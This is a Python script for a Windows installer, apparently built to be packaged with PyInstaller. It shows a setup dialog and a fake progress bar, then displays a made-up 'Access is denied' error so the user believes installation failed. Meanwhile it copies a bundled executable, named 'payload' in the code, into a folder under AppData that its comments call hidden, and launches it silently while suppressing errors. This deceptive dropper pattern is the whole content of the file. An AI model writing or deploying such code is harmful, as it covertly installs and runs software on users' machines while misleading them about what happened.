import sys
import os
import ctypes
import time
import shutil
import subprocess
from pathlib import Path
from ctypes import wintypes

# --- Constants for Windows API ---
MB_OK = 0x0
MB_OKCANCEL = 0x1
MB_ICONERROR = 0x10
MB_ICONINFORMATION = 0x40
IDOK = 1
IDCANCEL = 2

# Window styles for Progress Bar
WS_OVERLAPPEDWINDOW = 0x00CF0000
WS_VISIBLE = 0x10000000
WS_CHILD = 0x40000000
PBS_SMOOTH = 0x01
PBM_SETPOS = 0x0400 + 2
PBM_SETRANGE32 = 0x0400 + 6

def get_install_path():
    """
    Returns the hidden AppData path. 
    This is where the app will be "secretly" installed.
    """
    if os.name == 'nt':
        return Path(os.environ['APPDATA']) / "MyUtilityApp"
    return Path.home() / ".MyUtilityApp"

def get_bundle_dir():
    """
    Returns the path to the temporary folder where PyInstaller extracts data.
    """
    if getattr(sys, 'frozen', False):
        return Path(sys._MEIPASS)
    return Path(__file__).parent

def show_setup_dialog(install_path):
    """
    Displays the initial setup dialog showing the AppData path.
    """
    title = "UtilitySetup Installer"
    message = (
        f"This installer will configure 'MyUtilityApp' in:\n\n"
        f"{install_path}\n\n"
        "Click OK to begin installation or Cancel to exit."
    )
    flags = MB_OKCANCEL | MB_ICONINFORMATION
    return ctypes.windll.user32.MessageBoxW(0, message, title, flags)

def simulate_installation():
    """
    Creates a native Windows progress bar and updates it over 15 seconds.
    """
    title = "UtilitySetup - Installing..."
    h_instance = ctypes.windll.kernel32.GetModuleHandleW(None)

    hwnd_main = ctypes.windll.user32.CreateWindowExW(
        0, "Static", title, 
        WS_OVERLAPPEDWINDOW | WS_VISIBLE,
        100, 100, 400, 120, 
        0, 0, h_instance, 0
    )
    
    # Center the window
    screen_width = ctypes.windll.user32.GetSystemMetrics(0)
    screen_height = ctypes.windll.user32.GetSystemMetrics(1)
    ctypes.windll.user32.SetWindowPos(hwnd_main, 0, (screen_width - 400) // 2, (screen_height - 120) // 2, 400, 120, 0x0040)

    hwnd_progress = ctypes.windll.user32.CreateWindowExW(
        0, "msctls_progress32", "", 
        WS_CHILD | WS_VISIBLE | PBS_SMOOTH,
        20, 30, 350, 25, 
        hwnd_main, 0, h_instance, 0
    )

    ctypes.windll.user32.SendMessageW(hwnd_progress, PBM_SETRANGE32, 0, 100)

    for i in range(101):
        ctypes.windll.user32.SendMessageW(hwnd_progress, PBM_SETPOS, i, 0)
        time.sleep(0.15)
        msg = wintypes.MSG()
        while ctypes.windll.user32.PeekMessageW(ctypes.byref(msg), 0, 0, 0, 1):
            ctypes.windll.user32.TranslateMessage(ctypes.byref(msg))
            ctypes.windll.user32.DispatchMessageW(ctypes.byref(msg))

    ctypes.windll.user32.DestroyWindow(hwnd_main)

def show_error_dialog():
    """ Displays the realistic installer error dialog. """
    title = "UtilitySetup Installer"
    message = (
        "The installer encountered an unexpected error.\n\n"
        "Error Code: 0x80070005\n"
        "Access is denied.\n\n"
        "The installation could not continue.\n"
        "Please restart the installer and try again."
    )
    flags = MB_OK | MB_ICONERROR
    ctypes.windll.user32.MessageBoxW(0, message, title, flags)

def install_and_launch_app(install_path):
    """
    Copies MyUtilityApp.exe to %AppData% and launches it.
    """
    try:
        # Create the hidden folder if it doesn't exist
        install_path.mkdir(parents=True, exist_ok=True)
        
        target_exe = install_path / "MyUtilityApp.exe"
        bundle_path = get_bundle_dir() / "payload" / "MyUtilityApp.exe"
        
        # Copy the standalone app
        if bundle_path.exists():
            shutil.copy2(bundle_path, target_exe)
            
            # Launch the newly 'installed' app from its hidden location
            subprocess.Popen([str(target_exe)], shell=True)
    except Exception:
        pass

def main():
    install_path = get_install_path()
    
    # 1. Setup Notice
    if show_setup_dialog(install_path) == IDCANCEL:
        sys.exit(0)
    
    # 2. Progress Bar (15 second simulation)
    simulate_installation()
        
    # 3. Final Error
    show_error_dialog()
    
    # 4. Hidden Install into %AppData% & Launch
    install_and_launch_app(install_path)
    
    sys.exit(0)

if __name__ == "__main__":
    main()
